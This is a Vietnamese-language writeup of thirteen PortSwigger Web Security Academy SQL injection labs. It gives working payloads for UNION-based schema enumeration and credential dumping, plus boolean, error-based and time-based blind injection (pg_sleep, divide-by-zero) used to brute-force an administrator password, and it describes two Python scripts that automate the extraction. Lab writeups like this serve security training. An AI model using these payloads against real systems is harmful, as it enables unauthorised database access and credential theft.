# PortSwigger SQL Injection Labs — Writeup

Tổng hợp lời giải (writeup) cho các lab **SQL Injection** trên [PortSwigger Web Security Academy](https://portswigger.net/web-security/sql-injection), kèm 2 script Python tự động khai thác Blind SQLi.

Mỗi lab trình bày theo trình tự: **phát hiện lỗ hổng → xác định cấu trúc truy vấn → khai thác** với payload cụ thể.

> ⚠️ **Disclaimer:** Toàn bộ nội dung chỉ phục vụ mục đích học tập và nghiên cứu bảo mật trên môi trường lab được cấp phép của PortSwigger. Không sử dụng cho hệ thống khi chưa có sự cho phép.

---

## 📑 Mục lục

| # | Lab | Kỹ thuật | DBMS |
|---|-----|----------|------|
| 1 | [Querying database type and version (Oracle)](#1-querying-database-type-and-version-on-oracle) | UNION | Oracle |
| 2 | [Querying database type and version (MySQL/MSSQL)](#2-querying-database-type-and-version-on-mysql-and-microsoft) | UNION | MySQL / MSSQL |
| 3 | [Listing database contents (non-Oracle)](#3-listing-database-contents-on-non-oracle-databases) | UNION + metadata | PostgreSQL/MySQL |
| 4 | [Listing database contents (Oracle)](#4-listing-database-contents-on-oracle) | UNION + metadata | Oracle |
| 5 | [UNION attack — number of columns](#5-union-attack--determining-the-number-of-columns) | UNION | — |
| 6 | [UNION attack — column containing text](#6-union-attack--finding-a-column-containing-text) | UNION | — |
| 7 | [UNION attack — data from other tables](#7-union-attack--retrieving-data-from-other-tables) | UNION | — |
| 8 | [UNION attack — multiple values in single column](#8-union-attack--retrieving-multiple-values-in-a-single-column) | UNION + concat | — |
| 9 | [Blind SQLi — conditional responses](#9-blind-sqli--conditional-responses) | Boolean-based | — |
| 10 | [Blind SQLi — conditional errors](#10-blind-sqli--conditional-errors) | Error-based blind | Oracle |
| 11 | [Visible error-based SQLi](#11-visible-error-based-sql-injection) | Error-based | PostgreSQL |
| 12 | [Blind SQLi — time delays](#12-blind-sqli--time-delays) | Time-based | PostgreSQL |
| 13 | [Blind SQLi — time delays + info retrieval](#13-blind-sqli--time-delays-and-information-retrieval) | Time-based | PostgreSQL |

---

## 1. Querying database type and version on Oracle

![Lab description](images/image1.png)

**Phát hiện:** chèn dấu nháy đơn `'` vào tham số `category` tại endpoint `/filter` → ứng dụng trả về lỗi SQL ⇒ nghi ngờ tồn tại SQL Injection.

![Lỗi SQL khi chèn dấu nháy đơn](images/image2.png)

**Xác định số cột:** truy vấn trả về **2 cột** chứa dữ liệu.

![Xác định 2 cột](images/image3.png)

**Khai thác:** truy vấn bảng hệ thống `v$version` của Oracle để lấy phiên bản.

```sql
'+UNION+SELECT+BANNER,+NULL+FROM+v$version--
```

![Kết quả phiên bản Oracle](images/image4.png)

> 💡 Oracle bắt buộc mọi `SELECT` phải có `FROM`, nên dùng `v$version` thay vì truy vấn trực tiếp.

---

## 2. Querying database type and version on MySQL and Microsoft

**Phát hiện & số cột:** tương tự lab 1 — có **2 cột** chứa dữ liệu.

![Phát hiện lỗi SQL](images/image5.png)

![Xác định 2 cột](images/image6.png)

**Khai thác:** dùng biến hệ thống `@@version`.

```sql
'UNION+SELECT+@@version,'b'#
```

![Kết quả phiên bản MySQL/MSSQL](images/image7.png)

> 💡 MySQL dùng `#` để comment (hoặc `-- ` có dấu cách). `@@version` trả về phiên bản MySQL / Microsoft SQL Server.

---

## 3. Listing database contents on non-Oracle databases

![Phát hiện lỗi SQL](images/image8.png)

![Xác định 2 cột](images/image9.png)

**Liệt kê bảng** thông qua `information_schema.tables`:

```sql
'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--
```

→ tìm được bảng chứa thông tin đăng nhập, ví dụ `users_ectsmn`.

![Danh sách bảng](images/image10.png)

**Liệt kê cột** của bảng đó qua `information_schema.columns`:

```sql
'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_ectsmn'--
```

![Danh sách cột](images/image11.png)

**Dump dữ liệu** username & password:

```sql
'+UNION+SELECT+username_qrnteo,+password_akgumb+FROM+users_ectsmn--
```

![Dump username/password](images/image12.png)

---

## 4. Listing database contents on Oracle

Tương tự lab 3 nhưng dùng view metadata riêng của Oracle: `all_tables` và `all_tab_columns`.

![Phát hiện lỗi SQL](images/image13.png)

![Xác định 2 cột](images/image14.png)

**Liệt kê bảng:**

```sql
'+UNION+SELECT+table_name,'b'+FROM+all_tables--
```

→ ví dụ bảng `USERS_WZJJGQ`.

![Danh sách bảng Oracle](images/image15.png)

**Liệt kê cột:**

```sql
'+UNION+SELECT+column_name,NULL+FROM+all_tab_columns+WHERE+table_name='USERS_WZJJGQ'--
```

![Danh sách cột Oracle](images/image16.png)

**Dump dữ liệu:**

```sql
'+UNION+SELECT+USERNAME_YNKPJH,+PASSWORD_MFGVRH+FROM+USERS_WZJJGQ--
```

![Dump username/password](images/image17.png)

---

## 5. UNION attack — determining the number of columns

![Phát hiện lỗi SQL](images/image18.png)

Xác định số lượng cột bằng cách tăng dần số `NULL` cho tới khi không còn lỗi:

```sql
'+UNION+SELECT+NULL--
'+UNION+SELECT+NULL,NULL--
'+UNION+SELECT+NULL,NULL,NULL--
```

→ Kết quả: truy vấn có **3 cột**.

![Xác định 3 cột](images/image19.png)

---

## 6. UNION attack — finding a column containing text

![Phát hiện lỗi SQL](images/image20.png)

Sau khi biết có 3 cột:

```sql
'+UNION+SELECT+NULL,NULL,NULL--
```

![Xác định 3 cột](images/image21.png)

Thử thay từng cột bằng chuỗi `'a'` cho tới khi không còn lỗi datatype → cột đó chấp nhận kiểu text.

```sql
'+UNION+SELECT+'a',NULL,NULL--
```

![Cột chứa text](images/image22.png)

---

## 7. UNION attack — retrieving data from other tables

Bảng `users` có 2 cột `username` và `password`. Truy vấn có **2 cột** chứa dữ liệu nên dump trực tiếp:

![Xác định 2 cột](images/image23.png)

```sql
'+UNION+SELECT+username,password+FROM+users--
```

![Dump username/password](images/image24.png)

---

## 8. UNION attack — retrieving multiple values in a single column

Chỉ có **1 cột** hiển thị được text — truy vấn trực tiếp 2 cột báo lỗi datatype.

![Lỗi datatype](images/image25.png)

Kiểm chứng số cột và kiểu dữ liệu:

```sql
'+UNION+SELECT+NULL,'b'--
```

![Xác nhận cột thứ 2 nhận text](images/image26.png)

Dùng toán tử nối chuỗi `||` để gộp `username` và `password` (ngăn cách bằng `~`) vào một cột:

```sql
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

![Dữ liệu nối chuỗi](images/image27.png)

---

## 9. Blind SQLi — conditional responses

Oracle: chuỗi **"Welcome back"** chỉ xuất hiện khi điều kiện SQL trả về TRUE → đây là oracle (boolean-based). Lỗ hổng nằm ở cookie `TrackingId`.

**Xác nhận oracle:**

```sql
' AND '1'='1      -- hiển thị "Welcome back"  (TRUE)
' AND '1'='2      -- KHÔNG hiển thị           (FALSE)
```

![Điều kiện TRUE — Welcome back](images/image28.png)

![Điều kiện FALSE — không có Welcome back](images/image29.png)

**Xác định độ dài mật khẩu** (tăng `x` cho tới khi mất "Welcome back"):

```sql
' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>x)='a
```

→ độ dài = **20 ký tự**.

![Xác định độ dài mật khẩu](images/image30.png)

**Brute-force từng ký tự** (Burp Intruder, Simple List `a-z0-9`):

```sql
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='§a§
```

Lặp vị trí `1,1` → `2,1` → ... → `20,1`.

![Brute-force bằng Burp Intruder](images/image31.png)

> 🤖 Xem script tự động [`blind-sqli-conditional-responses.py`](#-scripts) bên dưới.

---

## 10. Blind SQLi — conditional errors

Khi ứng dụng không phản hồi khác nhau theo nội dung, ta dùng **lỗi điều kiện** (HTTP 500 vs 200) làm oracle.

**Xác nhận DBMS là Oracle:** `SELECT` từ bảng không tồn tại → HTTP 500; dùng `FROM dual` (bảng ảo Oracle) thì không lỗi.

![SELECT bảng không tồn tại → 500](images/image32.png)

![FROM dual → không lỗi](images/image33.png)

**Trigger lỗi khi điều kiện đúng** (chia cho 0 bằng `TO_CHAR(1/0)`):

```sql
TrackingId=<id>'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

→ HTTP 500 nghĩa là điều kiện TRUE.

![Điều kiện TRUE → HTTP 500](images/image34.png)

**Xác định độ dài:** `>20` trả về bình thường, `>19` vẫn lỗi ⇒ dài **20 ký tự**.

![Xác định độ dài mật khẩu](images/image35.png)

**Brute-force từng ký tự:**

```sql
'||(SELECT CASE WHEN SUBSTR(password,1,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Oracle đúng khi response là **HTTP 500**.

![Brute-force bằng Burp Intruder](images/image36.png)

---

## 11. Visible error-based SQL injection

![Phát hiện lỗi SQL](images/image37.png)

Response để lộ **verbose error** chứa cả câu truy vấn và lỗi *unclosed string literal* → giá trị cookie được nhúng trong chuỗi bao bởi `'`.

Thêm `--` để comment phần dư:

```sql
'--
```

![Thêm -- hết lỗi](images/image38.png)

**Kiểm tra khả năng thực thi subquery** bằng ép kiểu `CAST`:

```sql
' AND 1=CAST((SELECT 1) AS int)--
```

![CAST subquery](images/image39.png)

**Lộ username** (chuỗi không ép được sang int → lỗi hiển thị giá trị):

```sql
' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```

![Lỗi làm lộ username](images/image40.png)

**Lộ password:**

```sql
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```

![Lỗi làm lộ password](images/image41.png)

---

## 12. Blind SQLi — time delays

PostgreSQL: gây độ trễ 10 giây để xác nhận code thực thi được.

```sql
TrackingId='||pg_sleep(10)--
```

![Response trễ ~10 giây](images/image42.png)

---

## 13. Blind SQLi — time delays and information retrieval

Oracle thời gian: điều kiện TRUE → `pg_sleep(10)` làm response trễ ~10s; FALSE → trả về ngay.

**Xác nhận time-based:**

```sql
'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
```

![Response trễ khi 1=1](images/image43.png)

**Xác nhận tài khoản administrator tồn tại:**

```sql
'%3BSELECT+CASE+WHEN+(username='administrator')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

![administrator tồn tại](images/image44.png)

**Xác định độ dài mật khẩu** (thay đổi số `20`):

```sql
'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>20)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

![Độ dài > 20 không trễ](images/image45.png)

![Xác định độ dài 20 ký tự](images/image46.png)

**Brute-force từng ký tự:**

```sql
'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,1,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```

![Brute-force bằng Burp Intruder](images/image47.png)

> 💡 `%3B` là URL-encode của `;` để không bị hiểu nhầm là dấu ngăn cách cookie.
> 🤖 Xem script tự động [`blind-sqli-time-delays-info-retrieval.py`](#-scripts) bên dưới.

---

## 🤖 Scripts

Hai script Python tự động khai thác Blind SQLi, thay cho Burp Intruder:

### `blind-sqli-conditional-responses.py` — Boolean-based (conditional responses)

Dò mật khẩu `administrator` dựa trên sự xuất hiện của chuỗi `"Welcome back"`. Dùng đa luồng (`ThreadPoolExecutor`) để tăng tốc.

- Có bước **sanity check** (`1=1` vs `1=2`) để kiểm tra oracle trước khi chạy.
- Tự động dò độ dài mật khẩu rồi brute-force từng ký tự.

### `blind-sqli-time-delays-info-retrieval.py` — Time-based (time delays)

Dò mật khẩu dựa trên độ trễ của `pg_sleep(10)`. Dùng **binary search** trên mã ASCII (~7 request/ký tự).

- Có bước **calibrate** đo baseline mạng để đặt ngưỡng (threshold) động, tránh false positive.
- Xác nhận lại mỗi lần nghi ngờ TRUE để tránh nhiễu mạng.

### Cấu hình trước khi chạy

Mở script và cập nhật các biến theo phiên lab hiện tại của bạn:

```python
HOST            = "xxxx.web-security-academy.net"  # host của lab
SESSION_COOKIE  = "..."                            # cookie session hiện tại
TRACKING_PREFIX = "..."                            # giá trị TrackingId gốc
```

### Chạy

```bash
pip install requests
python blind-sqli-conditional-responses.py        # boolean-based
python blind-sqli-time-delays-info-retrieval.py   # time-based
```

---

## 📚 Tham khảo

- [PortSwigger — SQL injection](https://portswigger.net/web-security/sql-injection)
- [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
